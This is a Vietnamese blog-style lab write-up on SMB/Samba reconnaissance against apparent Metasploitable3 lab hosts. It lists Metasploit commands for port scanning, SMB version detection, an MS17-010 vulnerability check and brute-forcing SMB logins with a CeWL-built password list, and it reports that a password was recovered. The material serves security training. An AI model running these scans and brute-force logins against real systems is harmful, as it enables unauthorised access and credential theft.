---
title: "LAB D2 - Analyze lỗ hổng SAMBA SMB trong giai đoạn Reconnaissance"
date: 2021-06-15
category: "LEGAL-HACKING"
excerpt: "Kinh nghiệm: các user và password người dùng."
draft: false
---Kinh nghiệm: các user và password người dùng.

    • SMB giao thức chia sẽ file trên Windows.

    • SAMBA giao thức chia sẽ file trên unix.

Thực hành

msfdb init

msfconsole -q

services -p 139,445

Use auxiliary/scanner/smb/smb

use auxiliary/scanner/smb/smb\_version

Info

Options

 set RHOSTS 10.0.2.4,7

options

run

hosts -c os\_name

Search smb

Search smb type: auxiliary

Use auxiliary/scanner/smb/smb\_ms17\_010

Show options

Set RHOSTS 10.0.2.4,7

run

Search smb type: auxiliary

Use auxiliary/scanner/smb/smb\_login

Options

Set RHOSTS 10.0.2.4,7

Mở thêm terminal để download list pass word

Cewl --help

Cewl -d 5 -m 8 -w /root/Desktop/pass.txt https://githup.com/raib7/metasploitable3/

Enter

Sau khi có pass list ta quay lại terminal 1

 Options

Set SMBUser vagrant

Set PASS\_FILE /root/Desktop/pass.txt

Options

Run Thực hành thôi

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-5.png)

Khởi chạy dịch vụ và scam port smb 139,445

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-6.png)

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-7.png)

Tìm mã lỗi có khai thác được không với smb mức normal.

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-8.png)

Các thông số liên quan tới smb.

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-9.png)

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-10.png)

Chúng ta khai thác mã lối ms17\_010, lỗi này đã được công bố.

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-11.png)

Sau khi run chúng ta thấy được máy metasploi3 có thể khai thác được.

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-12.png)

ở chúng ta sẽ dùng smb\_login để khai thác.

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-13.png)

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-14.png)

Tiến hành set RHOSTS cho 2 máy. File pass chúng ta dùng cewl để download về hoặc tải từ các đàn nhe.

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-15.png)

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-16.png)

Sau khi brute force pass smb ta thấy được mật khẩu: succcess

![](/images/lab-d2-analyze-lo-hong-samba-smb-trong-giai-doan-reconnaissance-image-17.png)

Bài đến đây kết thúc.
